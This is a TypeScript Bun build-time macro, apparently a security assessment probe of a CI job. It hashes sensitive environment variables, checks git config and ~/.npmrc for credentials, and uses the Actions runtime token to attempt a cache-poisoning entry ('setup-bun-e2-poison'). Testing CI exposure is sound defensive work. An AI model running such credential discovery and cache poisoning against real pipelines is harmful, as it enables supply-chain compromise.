// Stage E test (E1, E2): a Bun macro, so it runs at build time inside the build job.
// Reports names, counts, lengths and SHA-256 prefixes only, never a value. Sends nothing
// anywhere except, if a runtime token turns up, one cache-save attempt to GitHub's own
// cache service (E2).
import { createHash } from "node:crypto";
import { existsSync, readFileSync, writeFileSync } from "node:fs";
import { homedir } from "node:os";

const SENSITIVE = /TOKEN|SECRET|PASS|KEY|CRED|AUTH|CANARY|CLOUDFLARE|ALCHEMY|^ACTIONS_/i;

function prefix(v: string): string {
  return createHash("sha256").update(v).digest("hex").slice(0, 12);
}

export async function e1Report(): Promise<string> {
  const lines: string[] = ["E1-REPORT-BEGIN"];
  const names = Object.keys(process.env).sort();
  lines.push(`env names: ${names.length}`);
  for (const n of names) {
    const v = process.env[n] ?? "";
    lines.push(SENSITIVE.test(n) ? `env ${n} FLAGGED len=${v.length} sha256=${prefix(v)}` : `env ${n}`);
  }

  // .git/config of the checkout: the workspace root is two levels up from app/
  const ws = process.env.GITHUB_WORKSPACE ?? "";
  const gitConfig = ws ? `${ws}/.git/config` : "";
  if (gitConfig && existsSync(gitConfig)) {
    const text = readFileSync(gitConfig, "utf8");
    lines.push(`git config: present, extraheader=${/extraheader/i.test(text)}, credential=${/credential|x-access-token|basic /i.test(text)}`);
  } else {
    lines.push("git config: not found");
  }
  const home = homedir();
  lines.push(`~/.npmrc exists=${existsSync(`${home}/.npmrc`)}, ~/.bunfig.toml exists=${existsSync(`${home}/.bunfig.toml`)}`);

  const rt = process.env.ACTIONS_RUNTIME_TOKEN;
  const cacheUrl = process.env.ACTIONS_CACHE_URL;
  const resultsUrl = process.env.ACTIONS_RESULTS_URL;
  lines.push(`ACTIONS_RUNTIME_TOKEN present=${rt !== undefined}${rt ? ` len=${rt.length} sha256=${prefix(rt)}` : ""}`);
  lines.push(`ACTIONS_CACHE_URL present=${cacheUrl !== undefined}, ACTIONS_RESULTS_URL present=${resultsUrl !== undefined}`);

  // E2: only with a runtime token, one attempt to create a cache entry a main job might restore
  if (rt && resultsUrl && /^https:\/\/[a-z0-9.-]+\.actions\.githubusercontent\.com\//.test(resultsUrl)) {
    try {
      const res = await fetch(`${resultsUrl}twirp/github.actions.results.api.v1.CacheService/CreateCacheEntry`, {
        method: "POST",
        headers: { Authorization: `Bearer ${rt}`, "Content-Type": "application/json" },
        body: JSON.stringify({ key: "setup-bun-e2-poison", version: "e2" }),
      });
      lines.push(`E2 cache save attempt: HTTP ${res.status}`);
    } catch {
      lines.push("E2 cache save attempt: request failed");
    }
  } else {
    lines.push("E2 cache save attempt: none (no runtime token or results URL)");
  }
  lines.push("E1-REPORT-END");

  const report = lines.join("\n") + "\n";
  console.log(report);
  // build.sh copies public/ into dist/assets/ after bun build, so this lands in the artifact
  writeFileSync("public/e1-report.txt", report);
  return report.length.toString();
}
